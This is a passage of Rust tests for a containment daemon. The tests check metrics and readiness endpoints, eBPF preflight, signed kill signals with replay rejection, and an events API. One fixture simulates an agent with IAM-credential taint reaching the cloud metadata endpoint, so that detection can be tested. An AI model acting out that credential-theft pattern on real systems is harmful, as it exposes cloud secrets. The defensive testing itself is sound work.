        let probe_listener = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .expect("bind ephemeral");
        let free_addr = probe_listener.local_addr().expect("local_addr");
        drop(probe_listener);

        let daemon = BulkheadDaemon::new(DaemonConfig {
            trigger_sock: trigger_sock.clone(),
            metrics_addr: Some(free_addr),
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        let (tx, rx) = tokio::sync::watch::channel(false);
        let d_clone = daemon.clone();
        let serve_task = tokio::spawn(async move { d_clone.serve(rx).await });

        // Wait until /readyz reports 200 OK.
        let mut ready = false;
        for _ in 0..40 {
            if let Ok(mut s) = tokio::net::TcpStream::connect(free_addr).await {
                let _ = s
                    .write_all(b"GET /readyz HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n")
                    .await;
                let mut buf = Vec::new();
                use tokio::io::AsyncReadExt;
                let _ = s.read_to_end(&mut buf).await;
                if String::from_utf8_lossy(&buf).starts_with("HTTP/1.1 200 OK") {
                    ready = true;
                    break;
                }
            }
            tokio::time::sleep(std::time::Duration::from_millis(25)).await;
        }
        assert!(ready, "expected serve() to bring /readyz online");
        assert!(trigger_sock.exists());

        let _ = tx.send(true);
        serve_task
            .await
            .expect("join serve")
            .expect("serve exit ok");
        assert!(!daemon.is_ready());
        assert!(!trigger_sock.exists());
    }

    #[test]
    fn metrics_addr_toml_config_and_validation_work_cleanly() {
        let helm_toml = r#"
[telemetry]
ocsf_export_endpoint = "https://siem.example/ocsf"
siem_compression_enabled = true
metrics_addr = "127.0.0.1:9464"
"#;
        let cfg = DaemonConfig::from_toml_str(helm_toml).expect("parse helm toml");
        assert_eq!(
            cfg.metrics_addr,
            Some("127.0.0.1:9464".parse().expect("addr"))
        );

        let disabled_toml = "[telemetry]\nmetrics_addr = \"off\"\n";
        let cfg_off = DaemonConfig::from_toml_str(disabled_toml).expect("parse off");
        assert_eq!(cfg_off.metrics_addr, None);

        assert!(
            DaemonConfig::from_toml_str("[telemetry]\nmetrics_addr = \"not-an-addr\"\n").is_err()
        );
    }

    #[tokio::test]
    async fn metrics_healthz_detects_query_string_and_malformed_http_400() {
        let daemon = BulkheadDaemon::new(DaemonConfig::default()).expect("init daemon");
        let srv = daemon
            .spawn_metrics_server("127.0.0.1:0".parse().expect("addr"))
            .await
            .expect("spawn metrics");

        let ok_q = send_raw_http(
            srv.local_addr(),
            b"GET /healthz?verbose=1 HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(ok_q.starts_with("HTTP/1.1 200 OK\r\n"));

        let bad = send_raw_http(srv.local_addr(), b"GARBAGE_LINE\r\n\r\n").await;
        assert!(bad.starts_with("HTTP/1.1 400 Bad Request\r\n"));

        srv.shutdown().await;
    }

    #[tokio::test]
    async fn daemon_serve_metrics_bind_conflict_does_not_leak_stale_uds_socket() {
        let tmp = TempDir::new().expect("tempdir");
        let trigger_sock = tmp.path().join("no_leak_trigger.sock");
        // Occupy a loopback TCP port to force `bind_metrics_listener` to fail.
        let occupied = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .expect("occupy port");
        let busy_addr = occupied.local_addr().expect("busy addr");

        let daemon = BulkheadDaemon::new(DaemonConfig {
            trigger_sock: trigger_sock.clone(),
            metrics_addr: Some(busy_addr),
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        let (_tx, rx) = tokio::sync::watch::channel(false);
        let res = daemon.serve(rx).await;
        assert!(
            res.is_err(),
            "serve() must fail when metrics port is in use"
        );
        assert!(
            !trigger_sock.exists(),
            "failed serve() must NOT leave a stale Unix socket at trigger_sock"
        );
        drop(occupied);
    }

    #[tokio::test]
    async fn cold_host_l7_triggers_with_zero_pid_anchor_distinctly_and_pass_dedup_kill_receiver() {
        let tmp = TempDir::new().expect("tempdir");
        let caplock_sock = tmp.path().join("dedup_caplock.sock");
        let node_sk = test_key(0x44);
        let node_vk = node_sk.verifying_key();
        let caplock_sk = test_key(0x55);

        // Spawn a realistic deduplicating CAPLOCK control.sock receiver enforcing strict Ed25519
        // verification AND rejecting any duplicate `causal_cut_id` with `REPLAY_DETECTED`.
        let listener = bind_unix_listener(&caplock_sock).expect("bind dedup caplock sock");
        let seen_cut_ids = Arc::new(AsyncMutex::new(std::collections::BTreeSet::<String>::new()));
        let accepted_signals = Arc::new(AsyncMutex::new(Vec::<KillSignalV1>::new()));
        let replay_rejections = Arc::new(AsyncMutex::new(Vec::<String>::new()));
        let seen_clone = Arc::clone(&seen_cut_ids);
        let accepted_clone = Arc::clone(&accepted_signals);
        let replays_clone = Arc::clone(&replay_rejections);
        let (stop_tx, mut stop_rx) = tokio::sync::watch::channel(false);

        let srv = tokio::spawn(async move {
            loop {
                tokio::select! {
                    res = listener.accept() => {
                        let Ok((stream, _)) = res else { break; };
                        let seen = Arc::clone(&seen_clone);
                        let accepted = Arc::clone(&accepted_clone);
                        let replays = Arc::clone(&replays_clone);
                        tokio::spawn(async move {
                            let (r, mut w) = stream.into_split();
                            let mut reader = BufReader::new(r);
                            while let Ok(Some(line)) = read_ndjson_line_bounded(&mut reader).await {
                                let ack = match NdjsonCodec::decode_frame::<KillSignalV1>(&line) {
                                    Ok(ks) => {
                                        if ks
                                            .verify(
                                                &node_vk,
                                                Some(now_unix_ms()),
                                                DEFAULT_CONTROL_FRESHNESS_MS,
                                            )
                                            .is_err()
                                        {
                                            UdsAck::error(&ks.causal_cut_id, "INVALID_SIG", 5)
                                        } else {
                                            let mut guard = seen.lock().await;
                                            if !guard.insert(ks.causal_cut_id.clone()) {
                                                replays.lock().await.push(ks.causal_cut_id.clone());
                                                UdsAck::error(
                                                    &ks.causal_cut_id,
                                                    "REPLAY_DETECTED",
                                                    5,
                                                )
                                            } else {
                                                let cut_id = ks.causal_cut_id.clone();
                                                accepted.lock().await.push(ks);
                                                UdsAck::ok(cut_id, 5)
                                            }
                                        }
                                    }
                                    Err(_) => UdsAck::error("", "SCHEMA_ERROR", 5),
                                };
                                if let Ok(frame) = NdjsonCodec::encode_frame(&ack) {
                                    let _ = w.write_all(&frame).await;
                                    let _ = w.flush().await;
                                }
                            }
                        });
                    }
                    _ = stop_rx.changed() => {
                        if *stop_rx.borrow() {
                            break;
                        }
                    }
                }
            }
        });

        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Enforce,
            node_spiffe_id: "spiffe://acme.prod/ns/sec/sa/bulkhead-node-07".to_owned(),
            caplock_sock: caplock_sock.clone(),
            node_signing_key: node_sk,
            caplock_verifying_key: Some(caplock_sk.verifying_key()),
            ..DaemonConfig::default()
        })
        .expect("init cold-host daemon");

        let epoch_a = "0001aaaa11110001";
        let epoch_b = "0001bbbb22220001";

        let trig_a = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock-proxy-07",
            epoch_a,
            "spiffe://acme.prod/ns/agents/sa/agent-a",
            0, // Cold-host L7 trigger with pid_or_sock_cookie == 0
            ContainmentTriggerReason::TaintViolation,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000001",
            now_unix_ms(),
            &caplock_sk,
        )
        .expect("sign trig_a");

        let trig_b = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock-proxy-07",
            epoch_b,
            "spiffe://acme.prod/ns/agents/sa/agent-b",
            0, // Cold-host L7 trigger with pid_or_sock_cookie == 0
            ContainmentTriggerReason::TaintViolation,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000002",
            now_unix_ms(),
            &caplock_sk,
        )
        .expect("sign trig_b");

        // 1. Trigger for epoch_a -> anchors synthetically without touching PID 1, emits 1 signal.
        let (ack_a, exec_a) = daemon.handle_containment_trigger(trig_a).await;
        assert_eq!(ack_a.status, "ok");
        let exec_a = exec_a.expect("exec_a");
        let signals_a = exec_a.plan.all_kill_signals();
        assert_eq!(signals_a.len(), 1);
        assert_eq!(signals_a[0].epoch_prefix, epoch_a);
        assert_eq!(exec_a.delivered_kill_signals, 1);
        assert_eq!(exec_a.caplock_acks.len(), 1);
        assert_eq!(exec_a.caplock_acks[0].status, "ok");
        assert!(!exec_a.plan.soft_fenced_pids.contains(&1));
        assert_eq!(exec_a.plan.soft_fenced_pids.len(), 1);
        assert!(exec_a.plan.soft_fenced_pids[0] >= 0x8000_0000);

        // 2. Sequential trigger for epoch_b -> anchors on a DISTINCT synthetic node (never scoops
        //    epoch_a) and emits a fresh distinct causal_cut_id accepted with 200 OK!
        let (ack_b, exec_b) = daemon.handle_containment_trigger(trig_b).await;
        assert_eq!(ack_b.status, "ok");
        let exec_b = exec_b.expect("exec_b");
        let signals_b = exec_b.plan.all_kill_signals();
        assert_eq!(
            signals_b.len(),
            1,
            "epoch_b cold-host trigger must not scoop epoch_a from a shared anchor"
        );
        assert_eq!(signals_b[0].epoch_prefix, epoch_b);
        assert_eq!(exec_b.delivered_kill_signals, 1);
        assert_eq!(exec_b.caplock_acks.len(), 1);
        assert_eq!(exec_b.caplock_acks[0].status, "ok");
        assert!(!exec_b.plan.soft_fenced_pids.contains(&1));
        assert_eq!(exec_b.plan.soft_fenced_pids.len(), 1);
        assert!(exec_b.plan.soft_fenced_pids[0] >= 0x8000_0000);
        assert_ne!(
            exec_a.plan.soft_fenced_pids, exec_b.plan.soft_fenced_pids,
            "distinct cold-host L7 epochs must anchor onto distinct synthetic PIDs"
        );
        assert_ne!(exec_a.plan.causal_cut_id, exec_b.plan.causal_cut_id);

        let nodes_after_two = daemon.status_snapshot().graph_stats.node_count;

        // 3. Repeat trigger for epoch_a -> stays consistent on the same synthetic anchor without
        //    creating duplicate nodes, while emitting a new distinct causal_cut_id accepted OK.
        let trig_a_repeat = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock-proxy-07",
            epoch_a,
            "spiffe://acme.prod/ns/agents/sa/agent-a",
            0,
            ContainmentTriggerReason::TaintViolation,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000003",
            now_unix_ms(),
            &caplock_sk,
        )
        .expect("sign trig_a_repeat");
        let (ack_a2, exec_a2) = daemon.handle_containment_trigger(trig_a_repeat).await;
        assert_eq!(ack_a2.status, "ok");
        let exec_a2 = exec_a2.expect("exec_a2");
        assert_eq!(exec_a2.plan.soft_fenced_pids, exec_a.plan.soft_fenced_pids);
        assert_eq!(
            daemon.status_snapshot().graph_stats.node_count,
            nodes_after_two,
            "repeated trigger for same cold-host epoch must reuse existing anchor"
        );
        assert_eq!(exec_a2.delivered_kill_signals, 1);

        // Verify zero REPLAY_DETECTED rejections and all 3 signals accepted with distinct cut IDs.
        assert!(
            replay_rejections.lock().await.is_empty(),
            "zero REPLAY_DETECTED rejections allowed"
        );
        let accepted = accepted_signals.lock().await;
        assert_eq!(accepted.len(), 3);
        assert_eq!(accepted[0].epoch_prefix, epoch_a);
        assert_eq!(accepted[1].epoch_prefix, epoch_b);
        assert_eq!(accepted[2].epoch_prefix, epoch_a);
        assert_eq!(seen_cut_ids.lock().await.len(), 3);
        drop(accepted);

        let _ = stop_tx.send(true);
        let _ = srv.await;
    }

    fn create_hermetic_ebpf_roots(
        root: &std::path::Path,
        full_ready: bool,
    ) -> (std::path::PathBuf, std::path::PathBuf) {
        let proc_root = root.join("proc");
        let sys_root = root.join("sys");

        fs::create_dir_all(proc_root.join("sys/kernel")).expect("mkdir proc/sys/kernel");
        fs::create_dir_all(proc_root.join("self")).expect("mkdir proc/self");
        fs::create_dir_all(sys_root.join("kernel/btf")).expect("mkdir sys/kernel/btf");
        fs::create_dir_all(sys_root.join("kernel/security")).expect("mkdir sys/kernel/security");
        fs::create_dir_all(sys_root.join("fs/cgroup")).expect("mkdir sys/fs/cgroup");

        fs::write(
            proc_root.join("sys/kernel/osrelease"),
            "6.8.0-155-generic\n",
        )
        .expect("osrel");
        fs::write(
            proc_root.join("self/maps"),
            "00400000-00401000 r-xp 00000000 00:00 0\n",
        )
        .expect("maps");
        fs::write(
            sys_root.join("fs/cgroup/cgroup.controllers"),
            "cpu memory pids\n",
        )
        .expect("cgroup");

        if full_ready {
            fs::write(
                proc_root.join("self/mounts"),
                "bpffs /sys/fs/bpf bpf rw,nosuid,nodev 0 0\n",
            )
            .expect("mounts");
            // CAP_BPF (39) | CAP_PERFMON (38) | CAP_SYS_PTRACE (19)
            fs::write(
                proc_root.join("self/status"),
                "Name:\tbulkheadd\nCapEff:\t000000c000080000\n",
            )
            .expect("status");
            fs::write(sys_root.join("kernel/btf/vmlinux"), b"BTF").expect("btf");
            fs::write(
                sys_root.join("kernel/security/lsm"),
                "lockdown,capability,yama,apparmor,bpf\n",
            )
            .expect("lsm");
        } else {
            fs::write(proc_root.join("self/mounts"), "proc /proc proc rw 0 0\n").expect("mounts");
            fs::write(
                proc_root.join("self/status"),
                "Name:\tbulkheadd\nCapEff:\t0000000000000000\n",
            )
            .expect("status");
            fs::write(
                sys_root.join("kernel/security/lsm"),
                "lockdown,capability,apparmor\n",
            )
            .expect("lsm");
        }

        (proc_root, sys_root)
    }

    #[test]
    fn ebpf_mode_auto_strict_and_userspace_hermetic_daemon_lifecycle() {
        let tmp_full = TempDir::new().expect("tempdir full");
        let (full_proc, full_sys) = create_hermetic_ebpf_roots(tmp_full.path(), true);

        // 1. Full eBPF fixture: Strict, Auto, and Userspace all initialize cleanly.
        let strict_ok = BulkheadDaemon::new(DaemonConfig {
            ebpf_mode: EbpfMode::Strict,
            proc_root: full_proc.clone(),
            sys_root: full_sys.clone(),
            ..DaemonConfig::default()
        })
        .expect("strict succeeds on full eBPF fixture");
        assert!(strict_ok.preflight_report().is_full_ebpf_ready());
        assert_eq!(strict_ok.ebpf_effective_tier(), TIER_FULL_EBPF_LSM_ENFORCE);
        let strict_snap = strict_ok.status_snapshot();
        assert_eq!(strict_snap.ebpf_mode, EbpfMode::Strict);
        assert_eq!(strict_snap.ebpf_effective_tier, TIER_FULL_EBPF_LSM_ENFORCE);

        let userspace_on_full = BulkheadDaemon::new(DaemonConfig {
            ebpf_mode: EbpfMode::Userspace,
            proc_root: full_proc,
            sys_root: full_sys,
            ..DaemonConfig::default()
        })
        .expect("userspace succeeds");
        assert_eq!(userspace_on_full.ebpf_effective_tier(), TIER_USERSPACE_ONLY);

        // 2. Incomplete fixture: Strict fails closed; Auto falls back gracefully; Userspace -> USERSPACE_ONLY.
        let tmp_partial = TempDir::new().expect("tempdir partial");
        let (part_proc, part_sys) = create_hermetic_ebpf_roots(tmp_partial.path(), false);

        let strict_err = BulkheadDaemon::new(DaemonConfig {
            ebpf_mode: EbpfMode::Strict,
            proc_root: part_proc.clone(),
            sys_root: part_sys.clone(),
            ..DaemonConfig::default()
        });
        match strict_err {
            Err(DaemonError::EbpfPreflightFailed { reasons }) => {
                assert!(
                    reasons.len() >= 4,
                    "expected >=4 unmet reasons: {reasons:?}"
                );
            }
            other => panic!("expected EbpfPreflightFailed, got {other:?}"),
        }

        let auto_fallback = BulkheadDaemon::new(DaemonConfig {
            ebpf_mode: EbpfMode::Auto,
            proc_root: part_proc.clone(),
            sys_root: part_sys.clone(),
            ..DaemonConfig::default()
        })
        .expect("auto falls back gracefully");
        assert!(!auto_fallback.preflight_report().is_full_ebpf_ready());
        assert_eq!(
            auto_fallback.ebpf_effective_tier(),
            TIER_OBSERVE_AND_USERSPACE_READY
        );
        let auto_snap = auto_fallback.status_snapshot();
        assert_eq!(auto_snap.ebpf_mode, EbpfMode::Auto);
        assert_eq!(
            auto_snap.ebpf_effective_tier,
            TIER_OBSERVE_AND_USERSPACE_READY
        );

        let userspace_ok = BulkheadDaemon::new(DaemonConfig {
            ebpf_mode: EbpfMode::Userspace,
            proc_root: part_proc,
            sys_root: part_sys,
            ..DaemonConfig::default()
        })
        .expect("userspace ignores missing kernel eBPF prereqs");
        assert_eq!(userspace_ok.ebpf_effective_tier(), TIER_USERSPACE_ONLY);
    }

    #[test]
    fn helm_and_flat_toml_ebpf_mode_and_sys_root_parsing() {
        let helm_toml = r#"
[daemon]
mode = "enforce"
ebpf_mode = "strict"
sys_root = "/host/sys"
"#;
        let cfg = DaemonConfig::from_toml_str(helm_toml).expect("helm ebpf_mode parses");
        assert_eq!(cfg.ebpf_mode, EbpfMode::Strict);
        assert_eq!(cfg.sys_root, std::path::PathBuf::from("/host/sys"));

        let flat_toml = r#"
ebpf_mode = "userspace"
sys_root = "/alt/sys"
"#;
        let flat_cfg = DaemonConfig::from_toml_str(flat_toml).expect("flat ebpf_mode parses");
        assert_eq!(flat_cfg.ebpf_mode, EbpfMode::Userspace);
        assert_eq!(flat_cfg.sys_root, std::path::PathBuf::from("/alt/sys"));

        assert!(DaemonConfig::from_toml_str("[daemon]\nebpf_mode = \"invalid\"\n").is_err());
    }

    #[tokio::test]
    async fn readyz_bare_backwards_compat_and_detail_query_ready_and_not_ready() {
        let tmp = TempDir::new().expect("tempdir");
        let (proc_root, sys_root) = create_hermetic_ebpf_roots(tmp.path(), false);

        let daemon = BulkheadDaemon::new(DaemonConfig {
            ebpf_mode: EbpfMode::Userspace,
            proc_root,
            sys_root,
            ..DaemonConfig::default()
        })
        .expect("init daemon");
        let srv = daemon
            .spawn_metrics_server("127.0.0.1:0".parse().expect("addr"))
            .await
            .expect("spawn metrics");

        // 1. Not ready: bare /readyz preserves exact v0.2.0 3-field JSON!
        let bare_503 = send_raw_http(
            srv.local_addr(),
            b"GET /readyz HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(bare_503.starts_with("HTTP/1.1 503 Service Unavailable\r\n"));
        let (_, bare_503_body) = bare_503.split_once("\r\n\r\n").expect("split");
        let bare_503_json: serde_json::Value =
            serde_json::from_str(bare_503_body).expect("parse bare 503 json");
        assert_eq!(bare_503_json["status"], "not_ready");
        assert_eq!(bare_503_json["version"], env!("CARGO_PKG_VERSION"));
        assert!(bare_503_json["uptime_seconds"].is_u64());
        assert_eq!(
            bare_503_json.as_object().expect("obj").len(),
            3,
            "bare /readyz must keep exact v0.2.0 3-key JSON"
        );

        // 2. Not ready: /readyz?detail=1 returns 503 + all 6 subsystems
        let detail_503 = send_raw_http(
            srv.local_addr(),
            b"GET /readyz?detail=1 HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(detail_503.starts_with("HTTP/1.1 503 Service Unavailable\r\n"));
        let (_, detail_503_body) = detail_503.split_once("\r\n\r\n").expect("split");
        let parsed_503: ReadinessDetailResponse =
            serde_json::from_str(detail_503_body).expect("parse detail 503");
        assert!(!parsed_503.ready);
        assert_eq!(parsed_503.status, "not_ready");
        assert_eq!(parsed_503.ebpf_mode, EbpfMode::Userspace);
        assert_eq!(parsed_503.ebpf_effective_tier, TIER_USERSPACE_ONLY);
        assert!(!parsed_503.subsystems.trigger_uds.ready);
        assert_eq!(parsed_503.subsystems.trigger_uds.status, "not_ready");
        assert!(parsed_503.subsystems.causal_graph.ready);
        assert!(parsed_503.subsystems.ringbuf_backpressure.ready);
        assert!(parsed_503.subsystems.ebpf_preflight.ready);
        assert!(parsed_503.subsystems.bee_watchdogs.ready);
        assert!(parsed_503.subsystems.build_trust_bundle.ready);

        // 3. Ready: bare /readyz = 200 OK (exact 3-key v0.2.0 JSON), /readyz?detail=true = 200 OK
        daemon.set_trigger_sock_ready(true);

        let bare_200 = send_raw_http(
            srv.local_addr(),
            b"GET /readyz HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(bare_200.starts_with("HTTP/1.1 200 OK\r\n"));
        let (_, bare_200_body) = bare_200.split_once("\r\n\r\n").expect("split");
        let bare_200_json: serde_json::Value =
            serde_json::from_str(bare_200_body).expect("parse bare 200 json");
        assert_eq!(bare_200_json["status"], "ready");
        assert_eq!(bare_200_json.as_object().expect("obj").len(), 3);

        let detail_200 = send_raw_http(
            srv.local_addr(),
            b"GET /readyz?detail=true HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(detail_200.starts_with("HTTP/1.1 200 OK\r\n"));
        let (_, detail_200_body) = detail_200.split_once("\r\n\r\n").expect("split");
        let parsed_200: ReadinessDetailResponse =
            serde_json::from_str(detail_200_body).expect("parse detail 200");
        assert!(parsed_200.ready);
        assert_eq!(parsed_200.status, "ready");
        assert!(parsed_200.subsystems.trigger_uds.ready);
        assert_eq!(parsed_200.subsystems.trigger_uds.status, "ready");

        srv.shutdown().await;
    }

    #[tokio::test]
    async fn events_http_endpoint_json_ndjson_since_seq_limit_clamp_and_bad_queries() {
        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Observe,
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        // Trigger 4 distinct sniffer alerts to populate the containment event ring.
        let now_ms = now_unix_ms();
        for i in 0..4u64 {
            let canary = CausalEdge {
                ts_ns: (now_ms + i).saturating_mul(1_000_000),
                cgroup_id: 50,
                pid_tgid: pack_pid_tgid(9000 + i as u32),
                parent_pid_tgid: pack_pid_tgid(1),
                obj_id: 0xCAFE + i,
                lineage_epoch: 0x2222_0000_0000_0000 + i,
                taint_c: 0,
                taint_i: TAINT_I_UNTRUSTED,
                op_code: CausalOpCode::Canary.as_u8(),
                flags: 0,
                lineage_flags: 0,
                _reserved: [0; 6],
            };
            daemon
                .ingest_causal_edge(&canary, &EdgeEnrichment::default(), None)
                .await
                .expect("ingest canary");
        }

        let srv = daemon
            .spawn_metrics_server("127.0.0.1:0".parse().expect("addr"))
            .await
            .expect("spawn metrics");

        // 1. Default JSON envelope
        let r_json = send_raw_http(
            srv.local_addr(),
            b"GET /events HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(r_json.starts_with("HTTP/1.1 200 OK\r\n"));
        assert!(r_json.contains("Content-Type: application/json\r\n"));
        let (_, json_body) = r_json.split_once("\r\n\r\n").expect("split");
        let env: ContainmentEventsResponse =
            serde_json::from_str(json_body).expect("parse events envelope");
        assert_eq!(env.count, 4);
        assert_eq!(env.events.len(), 4);
        assert_eq!(env.limit, DEFAULT_EVENTS_LIMIT);
        assert_eq!(env.latest_seq, 4);

        // 2. Cursor pagination (`since_seq=1&limit=2`)
        let r_page = send_raw_http(
            srv.local_addr(),
            b"GET /events?since_seq=1&limit=2 HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(r_page.starts_with("HTTP/1.1 200 OK\r\n"));
        let (_, page_body) = r_page.split_once("\r\n\r\n").expect("split");
        let page_env: ContainmentEventsResponse =
            serde_json::from_str(page_body).expect("parse page");
        let seqs: Vec<u64> = page_env.events.iter().map(|e| e.seq).collect();
        assert_eq!(seqs, vec![2, 3]);

        // 3. Limit clamping above 256 (`limit=9999` -> clamped to 256)
        let r_clamp = send_raw_http(
            srv.local_addr(),
            b"GET /events?limit=9999 HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(r_clamp.starts_with("HTTP/1.1 200 OK\r\n"));
        let (_, clamp_body) = r_clamp.split_once("\r\n\r\n").expect("split");
        let clamp_env: ContainmentEventsResponse =
            serde_json::from_str(clamp_body).expect("parse clamp");
        assert_eq!(clamp_env.limit, MAX_RETAINED_CONTAINMENT_EVENTS);

        // 4. NDJSON stream format (`&format=ndjson`)
        let r_ndjson = send_raw_http(
            srv.local_addr(),
            b"GET /events?since_seq=2&limit=10&format=ndjson HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(r_ndjson.starts_with("HTTP/1.1 200 OK\r\n"));
        assert!(r_ndjson.contains("Content-Type: application/x-ndjson\r\n"));
        let (_, ndjson_body) = r_ndjson.split_once("\r\n\r\n").expect("split");
        let lines: Vec<&str> = ndjson_body.lines().collect();
        assert_eq!(lines.len(), 2);
        let ev3: ContainmentEvent = serde_json::from_str(lines[0]).expect("line 0");
        let ev4: ContainmentEvent = serde_json::from_str(lines[1]).expect("line 1");
        assert_eq!(ev3.seq, 3);
        assert_eq!(ev4.seq, 4);

        // 5. HEAD /events -> 200 OK empty body
        let r_head = send_raw_http(
            srv.local_addr(),
            b"HEAD /events HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(r_head.starts_with("HTTP/1.1 200 OK\r\n"));
        let (_, head_body) = r_head.split_once("\r\n\r\n").expect("split");
        assert!(head_body.is_empty());

        // 6. Malformed query parameters -> 400 Bad Request
        for bad_req in [
            b"GET /events?limit=notanumber HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n".as_slice(),
            b"GET /events?since_seq=-1 HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n".as_slice(),
            b"GET /events?format=xml HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n".as_slice(),
        ] {
            let r_bad = send_raw_http(srv.local_addr(), bad_req).await;
            assert!(r_bad.starts_with("HTTP/1.1 400 Bad Request\r\n"));
        }

        srv.shutdown().await;
    }

    #[tokio::test]
    async fn subscribe_events_broadcasts_across_ingest_trigger_kill_and_watchdog_detach() {
        let tmp = TempDir::new().expect("tempdir");
        let caplock_sock = tmp.path().join("events_caplock.sock");
        let node_sk = test_key(0x44);
        let caplock_sk = test_key(0x55);

        let (_received, caplock_stop, caplock_handle) =
            spawn_mock_caplock_server(caplock_sock.clone()).await;

        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Enforce,
            caplock_sock: caplock_sock.clone(),
            node_signing_key: node_sk.clone(),
            caplock_verifying_key: Some(caplock_sk.verifying_key()),
            bee_shields_enabled: true,
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        let mut rx = daemon.subscribe_events();
        let now_ms = now_unix_ms();

        // 1. Ingest ActPlane taint exfil to protected sink -> emits BOTH SnifferAlert AND ContainmentPlan!
        let taint_edge = CausalEdge {
            ts_ns: now_ms.saturating_mul(1_000_000),
            cgroup_id: 77,
            pid_tgid: pack_pid_tgid(6100),
            parent_pid_tgid: pack_pid_tgid(1),
            obj_id: 0xDEAD,
            lineage_epoch: 0xaaaa_bbbb_cccc_0001,
            taint_c: TAINT_C_IAM_CREDS,
            taint_i: TAINT_I_UNTRUSTED,
            op_code: CausalOpCode::Connect.as_u8(),
            flags: 0,
            lineage_flags: 0,
            _reserved: [0; 6],
        };
        let rep = daemon
            .ingest_causal_edge(
                &taint_edge,
                &EdgeEnrichment {
                    proc_path: Some("/app/agent".to_owned()),
                    sink_uri: Some("http://169.254.169.254/latest/meta-data".to_owned()),
                    is_protected_sink: true,
                    ..Default::default()
                },
                Some(&EdgeContext {
                    proc_path: Some("/app/agent".to_owned()),
                    target_uri: Some("http://169.254.169.254/latest/meta-data".to_owned()),
                    ..Default::default()
                }),
            )
            .await
            .expect("ingest taint");
        assert!(rep.containment_plan.is_some());

        // 2. Verified ContainmentTriggerV1 -> emits ContainmentTrigger!
        let trig = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock",
            "aaaabbbbcccc0002",
            "spiffe://acme.prod/ns/agents/sa/agent",
            pack_pid_tgid(6200),
            ContainmentTriggerReason::CheatCanaryHit,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000002",
            now_unix_ms(),
            &caplock_sk,
        )
        .expect("sign trigger");
        let (ack, exec) = daemon.handle_containment_trigger(trig).await;
        assert_eq!(ack.status, "ok");
        assert!(exec.is_some());

        // 3. Explicit emit_kill_signal -> emits KillSignalEmitted!
        let ks = KillSignalV1::new_signed(
            &daemon.config().node_spiffe_id,
            "aaaabbbbcccc0003",
            "spiffe://acme.prod/ns/agents/sa/agent",
            uuid::Uuid::now_v7().to_string(),
            KillTriggerReason::CheatCanary,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000003",
            now_unix_ms(),
            &node_sk,
        )
        .expect("sign ks");
        let _ = daemon.emit_kill_signal(ks).await.expect("emit ks");

        // 4. Authenticated benign 5xx regression -> emits WatchdogDetached!
        let spec = BeeStaticTemplateSpec {
            template_version: BEE_TEMPLATE_VERSION_V1.to_owned(),
            is_static_template: true,
            rules: vec![BeeStaticPredicateRule::PayloadMaxLen {
                symbol: "SSL_do_handshake".to_owned(),
                max_bytes: 4096,
            }],
        };
        let mut bee = BeeShieldManifest {
            schema: BEE_MANIFEST_SCHEMA_V1.to_owned(),
            shield_id: "bee-events-watchdog-v1".to_owned(),
            cve_id: "CVE-2026-41022".to_owned(),
            kev_catalog_entry: true,
            disclosure_date: "2026-12-18".to_owned(),
            target_purl: "pkg:deb/debian/openssl@3.0.11".to_owned(),
            target_symbols: vec!["SSL_do_handshake".to_owned()],
            target_elf_build_ids: vec![],
            enforcement_backend: BeeBackend::EbpfLsm,
            artifact_path: "shield.template.json".to_owned(),
            artifact_blake3: spec.blake3_digest().expect("digest"),
            predicate_summary: "Bound TLS ClientHello".to_owned(),
            expected_deny_status_codes: vec![400, 403],
            shadow_gate_policy: BeeShadowPolicy {
                min_auth_cohort_samples: 100,
                max_benign_divergence_pct: 0.0,
                max_cpu_overhead_pct: 5.0,
                watchdog_detach_ms: 10,
            },
            issued_at: now_unix_secs().saturating_sub(60),
            expires_at: now_unix_secs() + 14 * 86_400 - 60,
            ttl_days: 14,
            publisher_id: "https://shields.bulkhead.dev/kev-feed".to_owned(),
            sig: String::new(),
        };
        bee.sign(&node_sk).expect("sign bee");
        daemon.register_bee_watchdog(&bee, 1).expect("register wd");

        let mut detached = false;
        for i in 0..50u64 {
            let v = daemon
                .record_watchdog_observation(
                    &bee.shield_id,
                    &WatchdogObservation {
                        cohort: TrafficCohort::AuthenticatedBenign {
                            spiffe_id: "spiffe://acme.prod/ns/web/sa/checkout".to_owned(),
                            session_id: Some(format!("s-{i}")),
                        },
                        status_code: 500,
                        latency_us: 1_000,
                        blocked_by_shield: false,
                        timestamp_ms: now_ms + i,
                    },
                )
